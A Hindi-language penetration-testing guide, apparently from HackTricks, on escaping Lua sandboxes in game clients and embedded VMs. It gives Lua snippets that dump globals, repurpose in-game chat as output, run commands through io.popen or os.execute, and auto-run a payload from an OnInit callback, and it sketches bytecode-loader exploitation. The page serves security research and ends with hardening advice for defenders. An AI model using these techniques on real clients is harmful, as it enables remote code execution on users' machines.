# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Lua सैंडबॉक्स को बायपास करना (एम्बेडेड VM, गेम क्लाइंट)

{{#include ../../../banners/hacktricks-training.md}}

यह पेज एप्लिकेशन (विशेषकर गेम क्लाइंट, प्लगइन या इन-ऐप स्क्रिप्टिंग इंजन) में एम्बेड किए गए Lua “सैंडबॉक्स” की जाँच करने और उनसे बाहर निकलने की व्यावहारिक तकनीकों का संकलन है। कई इंजन सीमित Lua परिवेश उपलब्ध कराते हैं, लेकिन शक्तिशाली ग्लोबल्स तक पहुँच छोड़ देते हैं, जिनसे मनमाने कमांड चलाए जा सकते हैं या बाइटकोड लोडर उपलब्ध होने पर नेटिव मेमोरी करप्शन भी हो सकता है।

मुख्य विचार:
- VM को एक अज्ञात परिवेश मानें: _G की सूची बनाएँ और पता लगाएँ कि कौन-से ख़तरनाक प्रिमिटिव उपलब्ध हैं।
- जब stdout/print ब्लॉक हो, तो नतीजे देखने के लिए VM के भीतर मौजूद किसी भी UI/IPC चैनल का आउटपुट माध्यम के रूप में दुरुपयोग करें।
- अगर io/os उपलब्ध हैं, तो अक्सर आपके पास सीधे कमांड चलाने की सुविधा होती है (io.popen, os.execute)।
- अगर load/loadstring/loadfile उपलब्ध हैं, तो तैयार किए गए Lua बाइटकोड को चलाकर कुछ संस्करणों में मेमोरी सुरक्षा को निष्प्रभावी किया जा सकता है (≤5.1 के वेरिफ़ायर को बायपास किया जा सकता है; 5.2 में वेरिफ़ायर हटा दिया गया), जिससे उन्नत शोषण संभव होता है।

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>सैंडबॉक्स किए गए परिवेश की सूची बनाएँ

- उपलब्ध टेबल/फ़ंक्शन की सूची बनाने के लिए ग्लोबल परिवेश डंप करें:

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- अगर print() उपलब्ध न हो, तो VM के भीतर के चैनलों का दूसरे काम में इस्तेमाल करें। MMO हाउसिंग स्क्रिप्ट VM का उदाहरण, जहाँ चैट आउटपुट केवल साउंड कॉल के बाद काम करता है; निम्नलिखित एक भरोसेमंद आउटपुट फ़ंक्शन बनाता है:<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

अपने लक्ष्य के लिए इस पैटर्न को सामान्यीकृत करें: स्ट्रिंग स्वीकार करने वाला कोई भी टेक्स्टबॉक्स, टोस्ट, लॉगर या UI कॉलबैक, जाँच-पड़ताल के लिए stdout की तरह काम कर सकता है।

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>io/os उपलब्ध होने पर सीधे कमांड चलाना

अगर सैंडबॉक्स में अभी भी मानक लाइब्रेरी io या os उपलब्ध है, तो संभवतः आप तुरंत कमांड चला सकते हैं:

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- कमांड क्लाइंट प्रोसेस के भीतर चलती है; बाहरी डिबगर को रोकने वाली कई एंटी-चीट/एंटी-डिबग परतें VM के भीतर प्रोसेस बनने से नहीं रोकेंगी।
- यह भी जाँचें: package.loadlib (मनमानी DLL/.so लोड करना), नेटिव मॉड्यूल के साथ require, LuaJIT का ffi (अगर मौजूद हो), और debug लाइब्रेरी (VM के भीतर विशेषाधिकार बढ़ा सकती है)।

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>ऑटो-रन कॉलबैक के ज़रिए ज़ीरो-क्लिक ट्रिगर

अगर होस्ट एप्लिकेशन क्लाइंट को स्क्रिप्ट भेजता है और VM में ऑटो-रन हुक (जैसे, OnInit/OnLoad/OnEnter) उपलब्ध हैं, तो स्क्रिप्ट लोड होते ही बिना किसी कार्रवाई के हमला करने के लिए अपना पेलोड वहाँ रखें:<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

ऐसा ही कोई अन्य कॉलबैक (OnLoad, OnEnter आदि) इस तकनीक को सामान्यीकृत करता है, जब स्क्रिप्ट क्लाइंट को भेजी जाती हैं और वहाँ अपने-आप चलती हैं।

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>जाँच-पड़ताल के दौरान खोजने योग्य ख़तरनाक प्रिमिटिव

_G की सूची बनाते समय, विशेष रूप से ये खोजें:
- io, os: io.popen, os.execute, फ़ाइल I/O, एनवायरनमेंट तक पहुँच।
- load, loadstring, loadfile, dofile: सोर्स या बाइटकोड चलाएँ; अविश्वसनीय बाइटकोड लोड करने की सुविधा।
- package, package.loadlib, require: डायनेमिक लाइब्रेरी लोड करना और मॉड्यूल की सतह।
- डीबग: setfenv/getfenv (≤5.1), getupvalue/setupvalue, getinfo, और hooks।
- केवल LuaJIT: मूल कोड को सीधे कॉल करने के लिए ffi.cdef, ffi.load।

न्यूनतम उपयोग के उदाहरण (यदि उपलब्ध हों):

Lua का loader API अलग-अलग संस्करणों में बदला है: Lua 5.1 में, `load` reader function से पढ़ता है और `loadstring` string से; Lua 5.2 का `load` string या reader function, दोनों स्वीकार करता है, और `loadstring` को उसके समकक्ष के रूप में deprecated कर दिया गया है।<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>वैकल्पिक escalation: Lua bytecode loaders का दुरुपयोग

जब load/loadstring/loadfile उपलब्ध हों, लेकिन io/os प्रतिबंधित हों, तो तैयार किए गए Lua bytecode का निष्पादन मेमोरी उजागर कर सकता है और उसमें करप्शन की संभावनाएँ पैदा कर सकता है। मुख्य तथ्य:
- Lua ≤ 5.1 में एक bytecode verifier शामिल था, जिसके ज्ञात bypass हैं।<sup>[[4]](#references)</sup>
- Lua 5.2 में verifier पूरी तरह हटा दिया गया (आधिकारिक रुख: applications को बस precompiled chunks अस्वीकार कर देने चाहिए), जिससे bytecode loading निषिद्ध न होने पर attack surface बढ़ जाता है।<sup>[[2]](#references)[[3]](#references)</sup>
- आमतौर पर तरीका यह होता है: VM के भीतर के आउटपुट के ज़रिए पॉइंटर लीक करना, प्रकार-भ्रम पैदा करने के लिए बाइटकोड तैयार करना (जैसे FORLOOP या अन्य ऑपकोड के आसपास), फिर मनमाने ढंग से पढ़ने/लिखने या नेटिव कोड निष्पादन तक पहुँचना।<sup>[[2]](#references)[[4]](#references)</sup>

यह तरीका engine/version-विशिष्ट है और इसके लिए RE की आवश्यकता होती है। गहराई से जानने, exploitation primitives और गेम में उदाहरण gadgetry के लिए संदर्भ देखें।

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>पहचान और सुरक्षा मज़बूत करने संबंधी नोट्स (रक्षकों के लिए)

- सर्वर पक्ष: उपयोगकर्ता scripts अस्वीकार करें या फिर से लिखें; सुरक्षित APIs की allowlist बनाएँ; io, os, load/loadstring/loadfile/dofile, package.loadlib, debug, ffi को हटाएँ या खाली bindings से बाँधें।
- क्लाइंट पक्ष: Lua को न्यूनतम _ENV के साथ चलाएँ, bytecode loading पर रोक लगाएँ, कड़े bytecode verifier या signature checks फिर से लागू करें, और client process से process creation रोकें।
- टेलीमेट्री: स्क्रिप्ट लोड होने के तुरंत बाद gameclient → चाइल्ड प्रोसेस बनने पर अलर्ट दें; इसे यूआई/चैट/स्क्रिप्ट इवेंट्स के साथ मिलाकर देखें।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [This House is Haunted: AION client में एक दशक पुराना RCE (housing Lua VM)](https://appsec.space/posts/aion-housing-exploit/)
- [2] [Bytecode Breakdown: Factorio की Lua सुरक्षा खामियों का विश्लेषण](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l (2009): bytecode verifier हटाने पर चर्चा](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Lua 5.1 bytecode का शोषण (verifier bypasses/notes सहित gist)](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Lua 5.1 संदर्भ पुस्तिका](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Lua 5.2 संदर्भ पुस्तिका](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
